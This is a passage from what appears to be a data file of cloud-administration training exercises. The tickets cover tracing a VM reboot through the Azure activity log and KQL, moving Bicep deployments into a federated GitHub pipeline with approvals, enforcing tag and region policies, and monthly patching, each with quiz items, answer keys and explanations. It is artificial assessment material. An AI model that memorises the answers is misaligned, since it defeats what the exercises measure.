        id: "diag",
        kind: "single",
        lesson: 1,
        prompt: "You want to search the activity log with KQL and keep it longer than 90 days. What is needed?",
        options: [
          { id: "a", label: "A diagnostic setting on the subscription that sends the activity log to a Log Analytics workspace." },
          { id: "b", label: "Nothing: AzureActivity fills automatically in every workspace." },
          { id: "c", label: "A larger daily cap on the workspace." },
          { id: "d", label: "A diagnostic setting on vm-erp01 only." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: the portal keeps the activity log for 90 days. To query it with KQL or keep it longer, add a diagnostic setting on the subscription. Logs from before the setting existed cannot be recovered.",
      },
      {
        id: "kql",
        kind: "single",
        lesson: 2,
        prompt: "Which query lists who restarted VMs in the last day, newest first?",
        options: [
          {
            id: "a",
            label:
              "AzureActivity | where TimeGenerated > ago(1d) | where OperationNameValue =~ \"MICROSOFT.COMPUTE/VIRTUALMACHINES/RESTART/ACTION\" | project TimeGenerated, Caller, Resource, ActivityStatusValue | sort by TimeGenerated desc",
          },
          { id: "b", label: "SELECT Caller FROM AzureActivity WHERE OperationNameValue = 'restart'" },
          {
            id: "c",
            label:
              "AzureActivity | project Resource | where OperationNameValue =~ \"MICROSOFT.COMPUTE/VIRTUALMACHINES/RESTART/ACTION\" | where TimeGenerated > ago(1d)",
          },
          {
            id: "d",
            label: "AzureActivity | where OperationNameValue == \"microsoft.compute/virtualmachines/restart/action\" | take 5",
          },
        ],
        answer: "a",
        explanation:
          "Lesson 2: KQL starts with the table, filters on time, uses =~ for case-insensitive text and projects the columns you need. SQL syntax is not KQL, dropping a column with project before a later step needs it loses it, and == on text is case-sensitive so a different case returns no rows.",
      },
      {
        id: "events",
        kind: "table",
        lesson: 4,
        prompt: "Match each Windows event ID from the guest log to what it means.",
        columns: ["Meaning"],
        rows: [
          { id: "e1074", label: "Event 1074", cells: [{ id: "e1074c", column: "Meaning" }] },
          { id: "e6008", label: "Event 6008", cells: [{ id: "e6008c", column: "Meaning" }] },
          { id: "e4625", label: "Event 4625", cells: [{ id: "e4625c", column: "Meaning" }] },
        ],
        options: [
          { id: "start", label: "A shutdown or restart was started by a process or user, with the account named" },
          { id: "unexpected", label: "The previous shutdown was unexpected" },
          { id: "failed", label: "A failed sign-in" },
          { id: "update", label: "A VM extension was installed" },
        ],
        answer: { e1074c: "start", e6008c: "unexpected", e4625c: "failed" },
        explanation:
          "Lesson 4: 1074 names the process or account that started a restart, 6008 means the last shutdown was unexpected (and 41 is a reboot without a clean shutdown), and 4625 is a failed sign-in.",
      },
      {
        id: "cause",
        kind: "single",
        lesson: 4,
        prompt: "Read the activity log, Resource Health and the guest events together. What can you say, with evidence?",
        options: [
          {
            id: "a",
            label:
              "At 02:01:12 UTC the guest OS restarted vm-erp01 itself, started by svchost.exe as NT AUTHORITY\\SYSTEM, right after a cumulative update installed. No person or Azure operation did it.",
          },
          { id: "b", label: "Raj restarted it, because his account appears at 02:12." },
          { id: "c", label: "Azure maintenance restarted it; Resource Health just did not notice." },
          { id: "d", label: "It was probably Ana, since she was working in the subscription at 01:41." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: a reboot needs the control-plane log and the guest log together. The activity log has no restart on vm-erp01, Resource Health shows no platform event, and event 1074 plus the update install point to Windows Update. State what the evidence shows, not a guess. Raj's 02:12 entry is a read after the restart, and Ana's 01:41 entry is a tag change on another VM.",
      },
      {
        id: "aws",
        kind: "single",
        lesson: 3,
        prompt: "The test copy of ERP runs on an EC2 instance in AWS. Which is the way to find who rebooted it in the last 90 days?",
        options: [
          { id: "a", label: "Search CloudTrail events for the RebootInstances event name, in the right region." },
          { id: "b", label: "Run a Logs Insights query over the application log group for the word reboot." },
          { id: "c", label: "Check the Windows event log; CloudTrail shows what happened inside the instance." },
          { id: "d", label: "Look in any region; CloudTrail event history is global." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: CloudTrail records API calls, so it answers who did something. Event history is per region and it does not show what happened inside the instance, which is why the guest log is a separate source.",
      },
      {
        id: "report",
        kind: "multi",
        lesson: 4,
        prompt: "Which items belong in the root-cause report?",
        options: [
          { id: "a", label: "The exact time (02:01:12 UTC) and the actor (the guest OS update process)." },
          { id: "b", label: "The queries used for the activity log and the Event table." },
          { id: "c", label: "The evidence that rules out a person and a platform event (no AzureActivity restart, Resource Health Available)." },
          { id: "d", label: "A fix: schedule update restarts in a maintenance window and alert on event 1074." },
          { id: "e", label: "A name to blame, to make the report conclusive." },
        ],
        answer: ["a", "b", "c", "d"],
        explanation:
          "Lesson 4: a good answer gives time, actor, action and evidence, and says how sure you are. Naming someone with no evidence is a guess presented as a cause.",
      },
      {
        id: "retention",
        kind: "multi",
        lesson: 5,
        prompt: "Which changes to the logging setup are right for cost and for the next investigation?",
        options: [
          { id: "a", label: "Send the subscription activity log to law-prod-uks and keep it for as long as the audit rules require." },
          { id: "b", label: "Set a retention period such as 30 days on the CloudWatch log group /app/erp-test." },
          { id: "c", label: "Find which tables cost the most with the Usage table before cutting anything." },
          { id: "d", label: "Set a daily cap on the workspace with no alert, to be safe." },
          { id: "e", label: "Cut law-prod-uks retention to 1 day." },
        ],
        answer: ["a", "b", "c"],
        explanation:
          "Lesson 5: keep what you need and nothing more. CloudWatch log groups keep events forever by default, so set retention on each. A daily cap with no alert can switch logging off during an incident, and cutting retention below what compliance and incidents need removes the evidence.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "devops-git-and-cicd-for-admins",
    slug: "deploy-from-a-pipeline",
    ticket: {
      id: "CHG-3048",
      title: "Deploy Infrastructure from a Pipeline",
      priority: "Normal",
      from: "Jamal Okafor, Developer",
      request:
        "Someone changed production in the portal last week and we cannot tell what. Can changes go through Git instead? We already have the Bicep templates; they live on a few laptops.",
      requirements: [
        "Templates in a repository, with nothing secret in it",
        "A pipeline that validates and previews every change",
        "An approval, from someone other than the author, before production",
        "No stored credentials: the pipeline signs in without a password",
        "Complete all parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Jamal's note",
        kind: "email",
        body:
          "Subject: Who changed the NSG?\n\nHi,\nLast Tuesday somebody opened port 8080 on the production network security group from the portal. Nobody remembers doing it and the activity log only shows a shared admin account. I would like every change to go through a pull request and a pipeline in repo contoso/infra, with a reviewer, and production to need a sign-off. Mei Lin Chen (platform lead) will approve production deployments. Our current pipeline draft uses a client secret and I am not sure that is right.\nThanks, Jamal",
      },
      {
        id: "repo",
        title: "Files on Jamal's laptop",
        kind: "table",
        body:
          "File | Notes\nmain.bicep | The templates for the network and web tier\ntest.bicepparam, prod.bicepparam | Parameter files per environment\n.github/workflows/infra.yml | Draft pipeline\nterraform.tfstate | Left over from a trial run\n.env | Holds AZURE_CLIENT_SECRET for the draft pipeline\nnotes.txt | Meeting notes",
      },
      {
        id: "draft",
        title: "Draft pipeline (excerpt)",
        kind: "log",
        body:
          "on:\n  push:\n    branches: [main]\n\njobs:\n  deploy-prod:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: azure/login@v2\n        with:\n          creds: ${{ secrets.AZURE_CREDENTIALS }}\n      - run: az deployment group create --resource-group rg-prod --template-file main.bicep --parameters prod.bicepparam --mode Complete\n\nNo preview step, no environment, no approval, and the job runs on every push to main.",
      },
      {
        id: "loginerror",
        title: "Login step after the team switched to federation",
        kind: "log",
        body:
          "Run azure/login@v2\nLogin failed with Error: AADSTS700213: No matching federated identity record found for presented assertion subject 'repo:contoso/infra:environment:production'.\n\nFederated credential on gh-deploy-prod:\n  issuer:   https://token.actions.githubusercontent.com\n  subject:  repo:contoso/infra:ref:refs/heads/main\n  audience: api://AzureADTokenExchange\n\nThe deploy-prod job uses 'environment: production'.",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "single",
        lesson: 2,
        prompt: "What does the pull request trail give Jamal that the shared admin account in the portal did not?",
        options: [
          { id: "a", label: "A record of exactly which lines changed, who proposed and approved them, and why." },
          { id: "b", label: "A backup of everything running in production." },
          { id: "c", label: "A guarantee that no change can ever be wrong." },
          { id: "d", label: "Faster deployments, because reviews are skipped for small changes." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a pull request shows the diff, keeps the review conversation and links the ticket, so it answers who changed production and when. Git records what you meant to deploy; it is not a backup of production.",
      },
      {
        id: "repo",
        kind: "multi",
        lesson: 1,
        prompt: "Which files from Jamal's laptop belong in the repository? Choose all that apply.",
        options: [
          { id: "bicep", label: "main.bicep" },
          { id: "params", label: "test.bicepparam and prod.bicepparam" },
          { id: "workflow", label: ".github/workflows/infra.yml" },
          { id: "state", label: "terraform.tfstate" },
          { id: "env", label: ".env" },
        ],
        answer: ["bicep", "params", "workflow"],
        explanation:
          "Lesson 1: templates, parameter files and pipeline files belong in Git. State files and files holding secrets do not. Add them to .gitignore so they are never committed.",
      },
      {
        id: "leak",
        kind: "single",
        lesson: 1,
        prompt: "Jamal admits the .env file with the client secret was committed and pushed last week, then deleted in a later commit. What should happen?",
        options: [
          { id: "a", label: "Nothing: the secret is gone from the latest version of the files." },
          { id: "b", label: "Treat the secret as leaked: revoke it and create a new one, because Git history is permanent." },
          { id: "c", label: "Force-push over the shared branch to erase the commit." },
          { id: "d", label: "Rename the file so scanners do not notice it." },
        ],
        answer: "b",
        explanation:
          "Lesson 1: a committed secret has to be treated as leaked even if a later commit deletes it. Revoke it and make a new one. A force-push on a shared branch can also erase other people's work.",
      },
      {
        id: "flow",
        kind: "order",
        lesson: 5,
        prompt: "Put one change to production in order, from the first step to the last.",
        items: [
          { id: "prod", label: "Mei Lin approves the production deployment" },
          { id: "branch", label: "Create a branch and edit the template" },
          { id: "merge", label: "Merge the approved pull request into main" },
          { id: "pr", label: "Push the branch and open a pull request" },
          { id: "testdeploy", label: "The pipeline deploys to the test environment" },
          { id: "review", label: "Read the what-if output, then a colleague reviews and approves the pull request" },
          { id: "check", label: "Check the resource and the run log" },
        ],
        answer: ["branch", "pr", "review", "merge", "testdeploy", "prod", "check"],
        explanation:
          "Lessons 2, 3 and 5: branch, open a pull request, preview with what-if and review, merge, deploy to test, then wait for the production approval and check the result in the portal and the run log.",
      },
      {
        id: "protect",
        kind: "multi",
        lesson: 2,
        prompt: "Which settings should Jamal turn on for the main branch? Choose all that apply.",
        options: [
          { id: "pr", label: "Require a pull request before merging" },
          { id: "approvals", label: "Require at least one approval" },
          { id: "checks", label: "Require the validation checks to pass" },
          { id: "push", label: "Let any developer push straight to main for small changes" },
          { id: "force", label: "Allow force pushes so mistakes can be tidied away" },
        ],
        answer: ["pr", "approvals", "checks"],
        explanation:
          "Lesson 2: branch protection can require a pull request, a number of approvals and passing checks before a merge. Direct pushes and force pushes defeat the review.",
      },
      {
        id: "jobs",
        kind: "table",
        lesson: 3,
        prompt: "Match each job in the pipeline to when it should run.",
        columns: ["Job", "When it runs"],
        rows: [
          { id: "j1", label: "Validate and what-if", cells: [{ id: "j1", column: "When it runs" }] },
          { id: "j2", label: "Deploy to test", cells: [{ id: "j2", column: "When it runs" }] },
          { id: "j3", label: "Deploy to production", cells: [{ id: "j3", column: "When it runs" }] },
        ],
        options: [
          { id: "pr", label: "On every pull request" },
          { id: "merge", label: "When a change merges to main" },
          { id: "approval", label: "After test succeeds and a reviewer approves" },
          { id: "push", label: "On every push to any branch, with no checks" },
        ],
        answer: { j1: "pr", j2: "merge", j3: "approval" },
        explanation:
          "Lesson 3: validate on every pull request, deploy to test when the pull request merges, and let production wait for an approval. The same code goes to each environment with different parameters.",
      },
      {
        id: "draftflaws",
        kind: "multi",
        lesson: 4,
        prompt: "Which problems in the draft pipeline must be fixed? Choose all that apply.",
        options: [
          { id: "nopreview", label: "There is no preview step, so the first sign of a delete would be the outage." },
          { id: "complete", label: "--mode Complete deletes resources that are not in the template." },
          { id: "noenv", label: "It deploys to production on every push to main with no environment or approval." },
          { id: "creds", label: "It signs in with a stored AZURE_CREDENTIALS secret instead of federation." },
          { id: "yaml", label: "Pipelines should not be written in YAML." },
        ],
        answer: ["nopreview", "complete", "noenv", "creds"],
        explanation:
          "Lessons 3 to 5: preview before you deploy, avoid Complete mode without a what-if, put production behind an environment with an approval, and replace the stored secret with federation. YAML pipelines are the normal way to keep a pipeline in the repository.",
      },
      {
        id: "subject",
        kind: "single",
        lesson: 6,
        prompt: "Read the login error. How should the federated credential be fixed?",
        options: [
          { id: "a", label: "Add the project's client secret to GitHub as a fallback." },
          { id: "b", label: "Create a federated credential whose subject is repo:contoso/infra:environment:production." },
          { id: "c", label: "Give the identity the Owner role on the subscription." },
          { id: "d", label: "Remove the environment from the job so the branch subject is used." },
        ],
        answer: "b",
        explanation:
          "Lesson 6: a job that uses an environment sends the environment subject, not the branch subject, and the subject must match a federated credential exactly. The environment subject also ties sign-in to the approval you protect it with. A secret or Owner role adds risk without fixing the mismatch, and dropping the environment would remove the approval.",
      },
      {
        id: "tokenperm",
        kind: "single",
        lesson: 6,
        prompt: "After the fix, the login step still cannot get a token. The job has no permissions block. What is missing?",
        options: [
          { id: "a", label: "permissions: id-token: write (and contents: read so checkout still works)." },
          { id: "b", label: "A GitHub secret named AZURE_PASSWORD." },
          { id: "c", label: "A second federated credential for pull requests." },
          { id: "d", label: "runs-on: windows-latest." },
        ],
        answer: "a",
        explanation:
          "Lesson 6: the job must be allowed to request the identity token. Without id-token: write the request fails. The client, tenant and subscription IDs are identifiers, so they can be variables rather than secrets.",
      },
      {
        id: "environment",
        kind: "multi",
        lesson: 5,
        prompt: "How should the production environment be set up in GitHub? Choose all that apply.",
        options: [
          { id: "reviewers", label: "Add Mei Lin's change approvers group as required reviewers." },
          { id: "self", label: "Turn on Prevent self-review so authors cannot approve their own deployment." },
          { id: "branch", label: "Limit deployment branches to main." },
          { id: "sameid", label: "Use the same identity for test and production to keep things simple." },
          { id: "owner", label: "Give the production identity Owner on the subscription." },
        ],
        answer: ["reviewers", "self", "branch"],
        explanation:
          "Lesson 5: put the approval before production, keep it separate from the author and limit the branches that may deploy. Lesson 6 adds that each environment gets its own identity with a role on its own resource group only.",
      },
      {
        id: "apikey",
        kind: "single",
        lesson: 5,
        prompt: "The web tier also needs an API key for a third-party payment service. Where should it live?",
        options: [
          { id: "a", label: "In a variable in the YAML file, marked as a comment." },
          { id: "b", label: "In a secret store: GitHub secrets, or Key Vault through a linked variable group. Never in the YAML." },
          { id: "c", label: "In the pull request description so reviewers can check it." },
          { id: "d", label: "In prod.bicepparam, in the repository." },
        ],
        answer: "b",
        explanation:
          "Lesson 5: the secrets that remain after federation belong in a secret store, are never echoed or passed on a command line, and are rotated on a schedule and when someone leaves.",
      },
      {
        id: "breakglass",
        kind: "single",
        lesson: 3,
        prompt: "Once deployment goes through the pipeline, what should happen to people's write access to production?",
        options: [
          { id: "a", label: "Keep it, so anyone can fix things quickly in the portal." },
          { id: "b", label: "Give people read access and the pipeline's identity the write access, with a recorded break-glass process for emergencies." },
          { id: "c", label: "Remove all access, including read." },
          { id: "d", label: "Share the pipeline's credentials with the team." },
        ],
        answer: "b",
        explanation:
          "Lesson 3: the audit trail is only true if people stop writing to production directly. Keep a break-glass process with its own approval and record, and fix the code afterwards.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "azure-policy-and-governance",
    slug: "enforce-required-tags-and-regions",
    ticket: {
      id: "CHG-3049",
      title: "Enforce Required Tags and Regions",
      priority: "Normal",
      from: "Sofia Patel, Cloud Finance Lead",
      request:
        "Our guidelines say every resource has an owner tag and lives in UK South or UK West. They are ignored. Can the platform stop untagged or out-of-region resources, without breaking the teams who are deploying today?",
      requirements: [
        "Require an owner tag on resources",
        "Allow only UK South and UK West",
        "Audit before deny, so nobody's pipeline breaks on day one",
        "Report compliance to Sofia, and record any approved exception with an end date",
        "Complete all parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Sofia's note",
        kind: "email",
        body:
          "Subject: Tags and regions\n\nHi,\nLast month's bill had 14 resources nobody would claim and a storage account in East US that holds customer exports. Our data must stay in the UK. The development team deploys from pipelines every morning and I do not want them blocked without warning. The old reporting app (owner: Marketing) cannot move out of North Europe until the end of March because the vendor has to migrate it.\nThanks, Sofia",
      },
      {
        id: "inventory",
        title: "Resources in the shop subscription today",
        kind: "table",
        body:
          "Resource | Region | owner tag\nvm-web01 | uksouth | shop\nst-reports | eastus | finance\nvm-batch | ukwest | (none)\napp-promo | uksouth | (none)\nsql-orders | northeurope | shop\nvm-web02 | ukwest | shop",
      },
      {
        id: "layout",
        title: "Where the subscriptions sit",
        kind: "table",
        body:
          "Management group | Subscriptions beneath it\nmg-contoso (root of the company's groups) | mg-landing-zones, mg-platform\nmg-landing-zones | sub-shop-prod, sub-shop-dev, sub-hr-prod\nmg-platform | sub-network, sub-identity\n\nA new landing zone subscription is created every few weeks.",
      },
      {
        id: "scan",
        title: "Compliance summary after an audit-mode assignment",
        kind: "log",
        body:
          "$ az policy state summarize --resource-group rg-shop-dev\n\nAssignment                 NonCompliantResources\n-------------------------  ---------------------\nallowed-regions            2\nrequire-owner-tag          2\n\nWaiting until owners have fixed these before switching to deny.",
      },
    ],
    parts: [
      {
        id: "rbacpolicy",
        kind: "single",
        lesson: 1,
        prompt: "A developer has Contributor on the subscription and deploys a VM in East US. Which statement is right?",
        options: [
          { id: "a", label: "RBAC controls who can act; Policy controls what a resource may look like, so Policy can still stop the East US deployment." },
          { id: "b", label: "Contributor overrides any policy, so the deployment always succeeds." },
          { id: "c", label: "RBAC and Policy are the same service with different names." },
          { id: "d", label: "Only a management group can deny a region; a subscription cannot." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: RBAC answers who can do something and Policy answers what a resource is allowed to look like. A Contributor can still be stopped by a policy that denies a region.",
      },
      {
        id: "scope",
        kind: "single",
        lesson: 1,
        prompt: "Where should the two rules be assigned so new landing zone subscriptions are covered automatically?",
        options: [
          { id: "a", label: "On each subscription, repeated whenever a new one is created." },
          { id: "b", label: "On the top-level management group, mg-contoso, so everything beneath it inherits them." },
          { id: "c", label: "On a single resource group in sub-shop-dev." },
          { id: "d", label: "On each virtual machine." },
        ],
        answer: "b",
        explanation:
          "Lesson 1: a rule that applies to everyone, such as approved regions, belongs on a top-level management group and flows down to every subscription and resource beneath it, including new ones. Assigning per subscription means repeated work and missed subscriptions.",
      },
      {
        id: "select",
        kind: "multi",
        lesson: 2,
        prompt: "Which policies should be assigned? Choose all that apply.",
        options: [
          { id: "locations", label: "The built-in Allowed locations definition, with uksouth and ukwest as parameters" },
          { id: "tag", label: "The built-in Require a tag on resources definition, with the tag name owner" },
          { id: "custom", label: "A custom definition written from scratch for the region rule, ignoring the built-in one" },
          { id: "mode", label: "Mode All for the tag rule, so every resource type is evaluated" },
        ],
        answer: ["locations", "tag"],
        explanation:
          "Lesson 2: use the built-in definitions and pass parameters; write a custom one only when no built-in fits. Mode Indexed is right for tag and region rules, because mode All gives confusing results on resource types that cannot have tags.",
      },
      {
        id: "effects",
        kind: "table",
        lesson: 2,
        prompt: "Match each effect to what it does to a matching resource.",
        columns: ["Effect", "What it does"],
        rows: [
          { id: "e1", label: "Audit", cells: [{ id: "e1", column: "What it does" }] },
          { id: "e2", label: "Deny", cells: [{ id: "e2", column: "What it does" }] },
          { id: "e3", label: "Modify", cells: [{ id: "e3", column: "What it does" }] },
          { id: "e4", label: "DeployIfNotExists", cells: [{ id: "e4", column: "What it does" }] },
        ],
        options: [
          { id: "record", label: "Allows the resource and records it as non-compliant" },
          { id: "block", label: "Blocks the create or update request" },
          { id: "props", label: "Adds, changes or removes properties such as tags" },
          { id: "related", label: "Deploys a related resource if it is missing, such as a diagnostic setting" },
          { id: "off", label: "Turns the rule off without removing it" },
        ],
        answer: { e1: "record", e2: "block", e3: "props", e4: "related" },
        explanation:
          "Lesson 2: Audit reports, Deny blocks, Modify changes properties such as tags, and DeployIfNotExists deploys a missing related resource. Disabled is the effect that turns a rule off.",
      },
      {
        id: "noncompliant",
        kind: "multi",
        lesson: 5,
        prompt: "Use the inventory. Which resources are non-compliant with at least one of the two rules? Choose all that apply.",
        options: [
          { id: "web01", label: "vm-web01" },
          { id: "reports", label: "st-reports" },
          { id: "batch", label: "vm-batch" },
          { id: "promo", label: "app-promo" },
          { id: "orders", label: "sql-orders" },
          { id: "web02", label: "vm-web02" },
        ],
        answer: ["reports", "batch", "promo", "orders"],
        explanation:
          "Lesson 5: st-reports (eastus) and sql-orders (northeurope) break the region rule. vm-batch and app-promo have no owner tag. vm-web01 and vm-web02 are in an allowed region and have the tag.",
      },
      {
        id: "denyexisting",
        kind: "single",
        lesson: 2,
        prompt: "After the switch to Deny, what happens to st-reports, the storage account that already exists in East US?",
        options: [
          { id: "a", label: "It is deleted at the next evaluation." },
          { id: "b", label: "It is moved to UK South automatically." },
          { id: "c", label: "It stays, but is marked non-compliant. Deny blocks new create and update requests; it never deletes what exists." },
          { id: "d", label: "It is shown as compliant because it was created before the rule." },
        ],
        answer: "c",
        explanation:
          "Lesson 2: Deny blocks the create or update request and never deletes an existing resource. Existing resources are scanned and reported as non-compliant, so someone has to fix or move them.",
      },
      {
        id: "rollout",
        kind: "order",
        lesson: 3,
        prompt: "Put the safe rollout in order.",
        items: [
          { id: "deny", label: "Switch the assignment to Deny, with the date announced" },
          { id: "assign", label: "Assign with an Audit effect or DoNotEnforce enforcement mode" },
          { id: "sandbox", label: "Try the rule in a sandbox scope and read the error" },
          { id: "fix", label: "Fix or exempt what would break, and warn the owners" },
          { id: "review", label: "Review the compliance results" },
          { id: "report", label: "Keep reporting, because drift and exemptions still need review" },
        ],
        answer: ["sandbox", "assign", "review", "fix", "deny", "report"],
        explanation:
          "Lessons 3, 5 and 6: test somewhere safe, assign in a mode that reports without blocking, read the results, fix or exempt, then switch to Deny and carry on measuring. Going straight to Deny blocks pipelines that worked yesterday.",
      },
      {
        id: "enforcement",
        kind: "single",
        lesson: 3,
        prompt: "The built-in Allowed locations definition denies. How can Sofia see its impact without blocking anyone?",
        options: [
          { id: "a", label: "Assign it with enforcement mode DoNotEnforce, which evaluates and reports but does not block." },
          { id: "b", label: "Assign it on a different tenant." },
          { id: "c", label: "Wait for the next outage to find out." },
          { id: "d", label: "Delete all non-compliant resources first." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: enforcement mode DoNotEnforce makes a policy report what it would do without blocking. That is the safe first step before switching to Default (enforced).",
      },
      {
        id: "exemption",
        kind: "single",
        lesson: 6,
        prompt: "The Marketing reporting app must stay in North Europe until the end of March. What is the right way to handle it?",
        options: [
          { id: "a", label: "Remove the region assignment from the whole management group." },
          { id: "b", label: "Add northeurope to the allowed list for everyone." },
          { id: "c", label: "Create an exemption on that app's resource group with category Waiver, an expiry date at the end of March and the ticket in its description." },
          { id: "d", label: "Grant an exemption on the whole subscription with no end date." },
        ],
        answer: "c",
        explanation:
          "Lesson 6: an exemption excuses one scope from one assignment without weakening the rule for everyone. Give it a category, an expiry date and a description naming the ticket, and keep it as narrow as the need. An exemption with no end date is a permanent hole. Exempt resources appear as exempt in the report, not compliant.",
      },
      {
        id: "remediate",
        kind: "multi",
        lesson: 3,
        prompt: "The finance team wants missing owner tags fixed automatically on existing resources. Which statements are true? Choose all that apply.",
        options: [
          { id: "modify", label: "A Modify effect can add the tag; a remediation task applies it to resources that already exist." },
          { id: "identity", label: "The assignment's managed identity needs the roles that make the change, or remediation fails with an authorization error." },
          { id: "audit", label: "A remediation task can fix resources flagged by an Audit or Deny effect." },
          { id: "owner", label: "A script can guess the correct owner value for every resource, so no one needs to be asked." },
        ],
        answer: ["modify", "identity"],
        explanation:
          "Lessons 3 and 6: remediation works for Modify and DeployIfNotExists, using the assignment's managed identity with the roles it needs. Audit and Deny cannot be remediated; you fix those resources yourself. Policy cannot judge intent, so a real owner still has to be named.",
      },
      {
        id: "aws",
        kind: "table",
        lesson: 4,
        prompt: "The company also runs one AWS organization. Match each Azure idea to its AWS counterpart.",
        columns: ["Azure", "AWS counterpart"],
        rows: [
          { id: "a1", label: "Management group", cells: [{ id: "a1", column: "AWS counterpart" }] },
          { id: "a2", label: "Azure Policy Deny (region rule)", cells: [{ id: "a2", column: "AWS counterpart" }] },
          { id: "a3", label: "Azure Policy Audit", cells: [{ id: "a3", column: "AWS counterpart" }] },
          { id: "a4", label: "Initiative", cells: [{ id: "a4", column: "AWS counterpart" }] },
        ],
        options: [
          { id: "ou", label: "Organizational unit (OU)" },
          { id: "scp", label: "Service control policy (SCP)" },
          { id: "config", label: "AWS Config rules, such as required-tags" },
          { id: "pack", label: "Conformance pack" },
          { id: "iam", label: "An IAM user" },
        ],
        answer: { a1: "ou", a2: "scp", a3: "config", a4: "pack" },
        explanation:
          "Lesson 4: management groups are like OUs, Deny is like an SCP, Audit is like Config rules (which detect but do not block), and an initiative is like a conformance pack.",
      },
      {
        id: "scp",
        kind: "multi",
        lesson: 4,
        prompt: "The AWS team writes an SCP that denies actions outside eu-west-2 and eu-west-1. Which statements are true? Choose all that apply.",
        options: [
          { id: "max", label: "An SCP sets the maximum permissions; it never grants access by itself." },
          { id: "global", label: "Global services such as IAM must be excluded, or the rule can lock people out." },
          { id: "mgmt", label: "SCPs do not restrict the organization's management account, so workloads should not run there." },
          { id: "block", label: "AWS Config will block a resource being created in the wrong region." },
        ],
        answer: ["max", "global", "mgmt"],
        explanation:
          "Lesson 4: an SCP restricts, it does not grant; global services need excluding from a region deny; the management account is not affected. AWS Config is detective: it reports after the fact and does not block creation.",
      },
      {
        id: "report",
        kind: "multi",
        lesson: 5,
        prompt: "Which items belong in the compliance report for this ticket? Choose all that apply.",
        options: [
          { id: "scope", label: "The scope and the assignments, with the compliant percentage before and after" },
          { id: "owners", label: "Non-compliant resources grouped by owner, with a deadline" },
          { id: "exceptions", label: "Exceptions granted, with their end dates, and the date Deny takes effect" },
          { id: "perfect", label: "A statement that 100% compliance proves the environment is secure" },
        ],
        answer: ["scope", "owners", "exceptions"],
        explanation:
          "Lesson 5: a report should lead to action, so say what was measured, who is behind each non-compliant resource and what exceptions exist. A full score only proves resources match the rules you wrote.",
      },
      {
        id: "code",
        kind: "single",
        lesson: 6,
        prompt: "The team wants the policy files to be reviewed and rolled back easily. What fits?",
        options: [
          { id: "a", label: "Policy as code: definitions, assignments and exemptions in Git, changed by pull request and deployed by a pipeline." },
          { id: "b", label: "Editing policies in the portal, which is faster." },
          { id: "c", label: "Keeping a spreadsheet of what was assigned." },
          { id: "d", label: "Putting the exemption expiry dates in a chat message." },
        ],
        answer: "a",
        explanation:
          "Lesson 6: keeping policy and exemptions in code gives review, history, a test stage and easy rollback, and each exemption's expiry date is visible in the file. Portal edits make Git stop describing what is enforced.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "patching-and-update-management",
    slug: "patch-the-servers-monthly",
    ticket: {
      id: "REQ-3050",
      title: "Patch the Servers Monthly",
      priority: "High",
      from: "Nina Haas, Security Analyst",
      request:
        "Three servers are four months behind on patches and one of them faces the internet. Please fix that, and make patching routine so it does not happen again.",
      requirements: [
        "A monthly maintenance window, agreed with the owners",
        "A test group patched first, then production",
        "A way to report servers that are not compliant",
        "Clear reboot rules, so the shop never loses both web servers at once",
        "Complete all parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Nina's note",
        kind: "email",
        body:
          "Subject: Patching\n\nHi,\nThe vulnerability scan flagged three servers. vm-web01 faces the internet and is missing a security update for a flaw that is known to be exploited. Last time someone patched by hand, both web servers rebooted together and the shop was down for ten minutes. I would like the work to be repeatable, with a quiet slot agreed with the shop team. Nobody has told me whether the cloud provider patches our virtual machines, so I assumed it did.\nThanks, Nina",
      },
      {
        id: "inventory",
        title: "Server inventory",
        kind: "table",
        body:
          "Server | OS | Environment | Exposure | Last patched | Tags\nvm-web01 | Windows Server | prod | internet-facing | 4 months ago | patch-ring=2, owner=shop\nvm-web02 | Windows Server | prod | internet-facing | 4 months ago | patch-ring=2, owner=shop\nvm-app01 | Ubuntu | prod | internal | 4 months ago | patch-ring=2, owner=shop\nvm-test01 | Windows Server | test | internal | 3 weeks ago | patch-ring=1, owner=shop\nvm-dev01 | Ubuntu | dev | internal | 2 weeks ago | patch-ring=1, owner=shop\nvm-batch01 | Windows Server | prod | internal | not assessed | (no patch-ring tag)\nsqldb-orders | Azure SQL Database | prod | private endpoint | managed by the provider | owner=shop",
      },
      {
        id: "assess",
        title: "Assessment of vm-web01",
        kind: "log",
        body:
          "$ az vm assess-patches --resource-group rg-shop-prod --name vm-web01\n\nstatus: Succeeded\ncriticalAndSecurityPatchCount: 4\notherPatchCount: 11\nrebootPending: false\n\nThe VM's patch mode is Manual, so Update Manager scheduled runs have skipped it for three months.",
      },
      {
        id: "shop",
        title: "Shop team's constraints",
        kind: "note",
        body:
          "Traffic is lowest on Saturday from 02:00 to 05:00 UK time. The shop runs on vm-web01 and vm-web02 behind a load balancer: one of them must always be serving. An update plus a reboot takes about 40 minutes per server. The company is in the UK, so the clocks change in spring and autumn.",
      },
    ],
    parts: [
      {
        id: "responsibility",
        kind: "table",
        lesson: 1,
        prompt: "Nina assumed the provider patches everything. Who patches each of these?",
        columns: ["Resource", "Who patches it"],
        rows: [
          { id: "r1", label: "vm-web01 guest operating system", cells: [{ id: "r1", column: "Who patches it" }] },
          { id: "r3", label: "The system underneath sqldb-orders (Azure SQL Database)", cells: [{ id: "r3", column: "Who patches it" }] },
          { id: "r2", label: "Software installed on vm-app01", cells: [{ id: "r2", column: "Who patches it" }] },
        ],
        options: [
          { id: "us", label: "The customer (us)" },
          { id: "provider", label: "The cloud provider" },
          { id: "nobody", label: "Nobody: it never needs patching" },
        ],
        answer: { r1: "us", r3: "provider", r2: "us" },
        explanation:
